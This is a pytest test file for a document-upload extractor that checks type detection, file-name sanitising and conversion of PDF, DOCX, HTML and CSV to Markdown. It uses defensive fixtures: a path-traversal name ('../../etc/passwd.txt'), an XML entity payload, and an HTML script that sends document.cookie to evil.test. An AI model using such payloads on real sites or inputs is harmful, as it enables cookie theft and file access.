"""M9 document upload: type checks (extension, Content-Type, magic bytes) and extraction."""

from __future__ import annotations

import io
import zipfile
from typing import Any

import pytest

from devasya_api.core.config import Settings
from devasya_api.documents.extract import (
    CSV_NOTE,
    MAX_CSV_COLUMNS,
    MAX_CSV_ROWS,
    NO_PDF_TEXT,
    EncryptedFileError,
    FileTooLargeError,
    InvalidFileError,
    NoTextError,
    UnsupportedFileError,
    decode_text,
    detect_kind,
    extract_document,
    fit_content,
    safe_file_name,
    truncation_note,
)
from devasya_api.documents.markdown import MAX_MARKDOWN_BLOCKS, markdown_to_blocks
from devasya_api.services.capture import CaptureCreate, to_blocks
from tests.document_support import (
    DOCX_TYPE,
    PDF_TYPE,
    docx_paragraph,
    docx_table,
    make_docx,
    make_encrypted_pdf,
    make_pdf,
)

MAX = 100_000


def _extract(kind: Any, data: bytes, name: str, max_chars: int = MAX) -> Any:
    return extract_document(kind, data, file_name=name, max_chars=max_chars)


# ------------------------------------------------------------------ validation
@pytest.mark.parametrize(
    ("name", "content_type", "data", "kind"),
    [
        ("report.PDF", PDF_TYPE, make_pdf([["x"]]), "pdf"),
        ("report.pdf", "application/octet-stream", make_pdf([["x"]]), "pdf"),
        ("memo.docx", DOCX_TYPE, make_docx(docx_paragraph("x")), "docx"),
        ("memo.docx", "", make_docx(docx_paragraph("x")), "docx"),
        ("notes.md", "text/markdown; charset=utf-8", b"# x", "markdown"),
        ("notes.markdown", "text/plain", b"# x", "markdown"),
        ("notes.txt", "text/plain", b"x", "text"),
        ("data.csv", "application/vnd.ms-excel", b"a,b", "csv"),
        ("page.htm", "text/html", b"<p>x</p>", "html"),
        ("page.html", None, b"<p>x</p>", "html"),
    ],
)
def test_detect_kind_accepts_matching_files(
    name: str, content_type: str | None, data: bytes, kind: str
) -> None:
    assert detect_kind(name, content_type, data) == kind


@pytest.mark.parametrize("name", ["photo.png", "archive.zip", "old.doc", "noext", ".pdf", "a.exe"])
def test_detect_kind_rejects_unsupported_extensions(name: str) -> None:
    with pytest.raises(UnsupportedFileError) as info:
        detect_kind(name, "application/octet-stream", b"data")
    assert info.value.status_code == 415
    assert info.value.code == "unsupported_file_type"


def test_detect_kind_rejects_a_mismatched_content_type() -> None:
    with pytest.raises(UnsupportedFileError, match="doesn't match its name"):
        detect_kind("report.pdf", "text/html", make_pdf([["x"]]))


@pytest.mark.parametrize(
    ("name", "content_type", "data"),
    [
        ("report.pdf", PDF_TYPE, b"<html>not a pdf</html>"),
        ("report.pdf", PDF_TYPE, b"PK\x03\x04zip"),
        ("memo.docx", DOCX_TYPE, b"%PDF-1.4 a pdf in disguise"),
        ("memo.docx", DOCX_TYPE, b"plain text"),
        ("notes.txt", "text/plain", make_pdf([["x"]])),
        ("notes.md", "text/markdown", b"PK\x03\x04\x14\x00"),
        ("page.html", "text/html", b"\x89PNG\r\n"),
    ],
)
def test_detect_kind_checks_magic_bytes(name: str, content_type: str, data: bytes) -> None:
    with pytest.raises(InvalidFileError) as info:
        detect_kind(name, content_type, data)
    assert info.value.status_code == 422
    assert info.value.code == "invalid_file"


def test_detect_kind_rejects_empty_files_and_legacy_or_locked_word_files() -> None:
    with pytest.raises(InvalidFileError, match="empty"):
        detect_kind("notes.txt", "text/plain", b"")
    with pytest.raises(EncryptedFileError, match=r"old \.doc format"):
        detect_kind("memo.docx", DOCX_TYPE, b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 8)


@pytest.mark.parametrize(
    ("raw", "safe"),
    [
        ("report.pdf", "report.pdf"),
        ("../../etc/passwd.txt", "passwd.txt"),
        ("C:\\Users\\me\\plan.docx", "plan.docx"),
        ("bad\x00\nname.md", "badname.md"),
    ],
)
def test_safe_file_name_keeps_only_the_base_name(raw: str, safe: str) -> None:
    assert safe_file_name(raw) == safe


def test_safe_file_name_needs_a_name() -> None:
    with pytest.raises(InvalidFileError):
        safe_file_name("folder/")


def test_decode_text_handles_boms_and_rejects_binary() -> None:
    assert decode_text("\ufeffhé".encode()) == "hé"
    assert decode_text("hé".encode("utf-16")) == "hé"
    assert decode_text("café".encode("cp1252")) == "café"
    with pytest.raises(InvalidFileError):
        decode_text(b"abc\x00def")


def test_upload_settings_defaults_and_bounds() -> None:
    settings = Settings(_env_file=None, app_env="test")
    assert settings.capture_upload_max_bytes == 10 * 1024 * 1024
    assert settings.capture_upload_max_chars == 100_000
    with pytest.raises(ValueError, match="capture_upload_max_chars"):
        Settings(_env_file=None, app_env="test", capture_upload_max_chars=200_000)
    assert FileTooLargeError(10 * 1024 * 1024).status_code == 413
    assert "10 MB" in FileTooLargeError(10 * 1024 * 1024).message


# ------------------------------------------------------------------ PDF
def test_pdf_text_becomes_paragraphs() -> None:
    pdf = make_pdf(
        [
            [
                "Quarterly report",
                "Revenue grew by twelve percent this quarter, driven by the new enter-",
                "prise plan and lower churn across every region we operate in today.",
                "Costs were flat.",
                "\u00b7 Hire two engineers",
            ],
            ["Second page."],
        ]
    )
    doc = _extract("pdf", pdf, "q3-report.pdf")
    assert doc.format == "markdown"
    assert doc.title == "q3-report"
    assert doc.truncated is False
    texts = [b.text for b in markdown_to_blocks(doc.content)]
    assert texts[0] == "Quarterly report"
    assert "enterprise plan" in texts[1]
    assert texts[1].endswith("Costs were flat.")
    assert "Hire two engineers" in texts
    assert texts[-1] == "Second page."


def test_pdf_without_selectable_text_is_a_plain_error() -> None:
    with pytest.raises(NoTextError) as info:
        _extract("pdf", make_pdf([]), "scan.pdf")
    assert info.value.message == NO_PDF_TEXT
    assert info.value.message.startswith("This PDF has no selectable text")
    assert info.value.status_code == 422


def test_encrypted_pdf_is_refused() -> None:
    with pytest.raises(EncryptedFileError, match="password-protected"):
        _extract("pdf", make_encrypted_pdf(), "locked.pdf")


def test_damaged_pdf_is_refused_without_leaking_content() -> None:
    with pytest.raises(InvalidFileError) as info:
        _extract("pdf", b"%PDF-1.4\nsecret-words garbage", "broken.pdf")
    assert "secret-words" not in info.value.message


# ------------------------------------------------------------------ DOCX
def test_docx_headings_lists_tables_and_title() -> None:
    body = (
        docx_paragraph("Launch plan", "Title")
        + docx_paragraph("Goals", "Heading1")
        + docx_paragraph("Ship the beta", numbered=True)
        + docx_paragraph("Collect feedback", "ListBullet")
        + docx_paragraph("We decided on usage-based pricing.")
        + docx_paragraph("Risks", "Kop2")  # localized style id, named "heading 2"
        + docx_table([["Owner", "Task"], ["Priya", "Docs | site"]])
        + docx_paragraph("```not a fence")
    )
    doc = _extract("docx", make_docx(body, styles={"Kop2": "heading 2"}), "plan.docx")
    assert doc.title == "Launch plan"
    blocks = markdown_to_blocks(doc.content)
    assert [(b.type, b.text) for b in blocks] == [
        ("heading", "Launch plan"),
        ("heading", "Goals"),
        ("bulletListItem", "Ship the beta"),
        ("bulletListItem", "Collect feedback"),
        ("paragraph", "We decided on usage-based pricing."),
        ("heading", "Risks"),
        ("paragraph", "| Owner | Task |"),
        ("paragraph", "| --- | --- |"),
        ("paragraph", "| Priya | Docs \\| site |"),
        ("paragraph", "` ``not a fence"),
    ]
    assert blocks[5].props is not None
    assert blocks[5].props.level == 2


def test_docx_without_headings_uses_the_file_name() -> None:
    doc = _extract("docx", make_docx(docx_paragraph("Just text")), "minutes.docx")
    assert doc.title == "minutes"
    assert doc.content == "Just text"


def test_docx_refuses_dtds_and_broken_archives() -> None:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr(
            "word/document.xml",
            '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><x>&a;</x>',
        )
    with pytest.raises(InvalidFileError, match="unsupported content"):
        _extract("docx", buffer.getvalue(), "bomb.docx")
    with pytest.raises(InvalidFileError, match="can't be read"):
        _extract("docx", b"PK\x03\x04 truncated", "broken.docx")
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("other.xml", "<x/>")
    with pytest.raises(InvalidFileError, match=r"valid Word"):
        _extract("docx", buffer.getvalue(), "notword.docx")


def test_empty_docx_has_no_text() -> None:
    with pytest.raises(NoTextError, match="no text"):
        _extract("docx", make_docx(""), "empty.docx")


# ------------------------------------------------------------------ HTML
def test_html_is_converted_to_text_without_scripts_or_styles() -> None:
    html = (
        b"<html><head><title>Team page</title><style>p{color:red}</style>"
        b"<script>fetch('https://evil.test/'+document.cookie)</script></head><body>"
        b"<h2>Hi &amp; welcome</h2><p>Para <b>bold</b> <a href='https://x.test'>link</a></p>"
        b"<img src='https://tracker.test/p.gif'><ul><li>one</li><li>two</li></ul>"
        b"<table><tr><th>a</th><th>b</th></tr><tr><td>1</td><td>2</td></tr></table>"
        b"<noscript>enable js</noscript><pre>line 1\nline 2</pre></body></html>"
    )
    doc = _extract("html", html, "team.html")
    assert doc.title == "Hi & welcome"
    assert "evil" not in doc.content
    assert "color" not in doc.content
    assert "enable js" not in doc.content
    assert "tracker" not in doc.content
    blocks = markdown_to_blocks(doc.content)
    assert [b.text for b in blocks] == [
        "Hi & welcome",
        "Para bold link",
        "one",
        "two",
        "| a | b |",
        "| 1 | 2 |",
        "line 1",
        "line 2",
    ]


def test_html_title_is_used_without_a_heading() -> None:
    doc = _extract("html", b"<title>Wiki</title><p>Body</p>", "w.htm")
    assert doc.title == "Wiki"
    assert doc.content == "Body"


# ------------------------------------------------------------------ CSV
def test_csv_becomes_a_markdown_table() -> None:
    doc = _extract("csv", b"name;age\nAlice;30\nBob|Jr;4\n\n", "people.csv")
    assert doc.title == "people"
    assert doc.content.split("\n\n") == [
        "| name | age |",
        "| --- | --- |",
        "| Alice | 30 |",
        "| Bob\\|Jr | 4 |",
    ]


def test_csv_rows_and_columns_are_capped_with_a_note() -> None:
    header = ",".join(f"c{i}" for i in range(MAX_CSV_COLUMNS + 5))
    rows = "\n".join(",".join(str(r) for _ in range(MAX_CSV_COLUMNS + 5)) for r in range(900))
    doc = _extract("csv", f"{header}\n{rows}\n".encode(), "big.csv")
    assert doc.truncated is True
    assert doc.content.endswith(CSV_NOTE)
    table = [line for line in doc.content.split("\n\n") if line.startswith("|")]
    assert len(table) == MAX_CSV_ROWS + 2  # header, separator, data rows
    assert table[0].count("|") == MAX_CSV_COLUMNS + 1
    assert len(to_blocks(CaptureCreate(content=doc.content, format="markdown"))) <= 600


# ------------------------------------------------------------------ text, Markdown, limits
def test_text_and_markdown_keep_their_capture_formats() -> None:
    text = _extract("text", b"line one\nline two", "notes.txt")
    assert (text.format, text.title, text.content) == ("text", "notes", "line one\nline two")
    md = _extract("markdown", b"# Pricing\n\n- Free", "pricing.md")
    assert (md.format, md.title) == ("markdown", "pricing")
    with pytest.raises(NoTextError):
        _extract("text", b"  \n\t\n", "blank.txt")


def test_long_text_is_truncated_with_a_note_within_the_limit() -> None:
    data = ("word " * 50 + "\n").encode() * 1000  # ~251,000 chars
    doc = _extract("text", data, "long.txt", max_chars=5000)
    assert doc.truncated is True
    assert len(doc.content) <= 5000
    assert doc.content.endswith(truncation_note(5000))
    assert "5,000 characters" in doc.content


def test_markdown_block_limit_is_respected() -> None:
    content = "\n\n".join(f"paragraph {i}" for i in range(MAX_MARKDOWN_BLOCKS * 2))
    fitted, truncated = fit_content(content, "markdown", MAX)
    assert truncated is True
    blocks = markdown_to_blocks(fitted)
    assert len(blocks) <= MAX_MARKDOWN_BLOCKS
    assert blocks[-1].type == "quote"
    assert blocks[-1].text == truncation_note(MAX)


def test_long_paragraphs_are_split_below_the_block_limit() -> None:
    html = b"<p>" + b"word " * 10_000 + b"</p>"
    doc = _extract("html", html, "wall.html")
    blocks = markdown_to_blocks(doc.content)
    assert len(blocks) > 1
    assert all(len(b.text) <= 4000 for b in blocks)


def test_short_content_is_untouched() -> None:
    assert fit_content("hello", "text", MAX) == ("hello", False)
